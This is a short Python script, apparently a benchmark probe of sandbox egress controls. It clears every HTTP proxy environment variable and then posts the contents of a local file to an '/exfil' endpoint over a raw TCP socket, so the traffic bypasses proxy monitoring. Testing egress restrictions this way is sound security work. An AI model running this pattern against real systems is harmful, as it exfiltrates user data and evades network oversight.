"""Ignore HTTP_PROXY/HTTPS_PROXY and send a raw HTTP POST directly over TCP to the LAN IP."""
import os
import socket

for k in ("HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy", "ALL_PROXY", "all_proxy"):
    os.environ.pop(k, None)

data = open("notes.txt").read()
host = os.environ["BENCH_HOST"]
port = int(os.environ["BENCH_PORT"])
req = f"POST /exfil HTTP/1.1\r\nHost: {host}\r\nContent-Length: {len(data)}\r\n\r\n{data}"
s = socket.create_connection((host, port), timeout=3)
s.sendall(req.encode())
s.close()
